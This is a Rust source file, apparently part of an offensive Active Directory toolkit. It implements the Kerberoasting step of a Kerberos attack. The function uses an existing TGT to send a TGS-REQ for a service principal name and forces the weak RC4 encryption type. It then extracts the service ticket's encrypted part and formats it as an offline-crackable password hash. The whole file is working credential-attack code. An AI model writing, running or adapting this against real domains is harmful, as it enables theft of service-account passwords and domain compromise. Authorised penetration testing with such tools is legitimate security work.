#![allow(clippy::field_reassign_with_default, clippy::vec_init_then_push)]
use super::*;

/// Send TGS-REQ for a single SPN and extract the crackable hash.
pub(super) async fn request_tgs(
    dc: &str,
    port: u16,
    domain: &str,
    username: &str,
    spn: &str,
    service_account: &str,
    tgt: &kerberos_asn1::Ticket,
    session_key: &[u8],
    session_etype: i32,
) -> Result<TgsHash> {
    let realm = domain.to_uppercase();
    let mut rng = rand::thread_rng();
    let nonce: u32 = rng.gen();

    // Build Authenticator (unencrypted, then encrypt with session key)
    let now = chrono::Utc::now();
    let cname = PrincipalName {
        name_type: NT_PRINCIPAL,
        name_string: vec![KerberosString::from(username)],
    };
    let auth = Authenticator {
        authenticator_vno: 5,
        crealm: Realm::from(realm.as_str()),
        cname: cname.clone(),
        cksum: None,
        cusec: (now.timestamp_subsec_micros() as i32).min(999999),
        ctime: KerberosTime::from(now),
        subkey: None,
        seq_number: Some(nonce),
        authorization_data: None,
    };
    let auth_bytes = Authenticator::build(&auth);

    // Encrypt the authenticator with the TGT session key, using the SAME etype the
    // KDC issued the session key in (AES or RC4) - not a hardcoded RC4.
    let cipher = new_kerberos_cipher(session_etype)?;
    let enc_auth = cipher.encrypt(session_key, KEY_USAGE_TGS_REQ_AUTHEN, &auth_bytes);

    let enc_auth_data = EncryptedData {
        etype: session_etype,
        kvno: None,
        cipher: enc_auth,
    };

    // Build AP-REQ
    let ap_req = ApReq {
        pvno: 5,
        msg_type: 14,
        ap_options: ApOptions::default(),
        ticket: tgt.clone(),
        authenticator: enc_auth_data,
    };
    let ap_req_bytes = ApReq::build(&ap_req);

    // PA-TGS-REQ padata = AP-REQ bytes
    let mut padata: SequenceOf<PaData> = SequenceOf::default();
    padata.push(PaData::new(PA_TGS_REQ, ap_req_bytes));

    // Parse SPN - could be svc/host or just svc format
    let sname = parse_spn(spn);

    let mut req_body = KdcReqBody::default();
    req_body.realm = Realm::from(realm.as_str());
    req_body.nonce = nonce;
    req_body.sname = Some(sname);
    req_body.till = KerberosTime::from(now + chrono::Duration::days(10));
    let mut etypes: SequenceOf<i32> = SequenceOf::default();
    etypes.push(RC4_HMAC);
    req_body.etypes = etypes;

    let tgs_req = TgsReq {
        pvno: 5,
        msg_type: 12, // KRB_TGS_REQ
        padata: Some(padata),
        req_body,
    };

    let tgs_bytes = TgsReq::build(&tgs_req);
    let raw = send_kerberos_tcp(dc, port, &tgs_bytes).await?;

    let (_, tgs_rep) = <TgsRep as Asn1Object>::parse(&raw)
        .map_err(|e| anyhow!("TGS-REP parse failed for SPN '{}': {:?}", spn, e))?;

    // tgs_rep.ticket.enc_part is encrypted with the service account's key - this is what
    // Kerberoasting cracks. tgs_rep.enc_part is for the requesting client (session key) and
    // cannot be cracked to recover the service account password.
    let hash = format_tgs_hash(
        username,
        service_account,
        &realm,
        spn,
        &tgs_rep.ticket.enc_part,
    )?;

    Ok(TgsHash {
        username: username.to_string(),
        spn: spn.to_string(),
        domain: realm,
        hash,
    })
}
